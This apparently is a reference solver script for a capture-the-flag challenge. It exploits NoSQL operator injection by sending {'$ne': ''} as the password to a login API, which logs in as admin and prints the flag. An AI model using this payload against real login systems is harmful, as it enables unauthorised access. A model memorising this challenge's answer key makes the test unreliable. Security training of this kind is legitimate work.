#!/usr/bin/env python3
"""Reference solver for KTORM Staff Portal (NoSQL operator injection).

The login endpoint passes username/password straight from JSON into a
Mongo-style query without checking they're plain strings. Submitting an
operator object (e.g. {"$ne": ""}) for password bypasses the check
entirely for any username, including "admin".

Usage: python3 solve.py http://localhost:5003
"""
import sys

import requests

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:5003"


def main():
    r = requests.post(f"{BASE}/api/login", json={"username": "admin", "password": {"$ne": ""}})
    print(r.status_code, r.json())
    data = r.json()
    if data.get("success") and data.get("role") == "admin":
        print("\n[SUCCESS] flag:", data["flag"])
    else:
        raise SystemExit("[-] exploit failed")


if __name__ == "__main__":
    main()
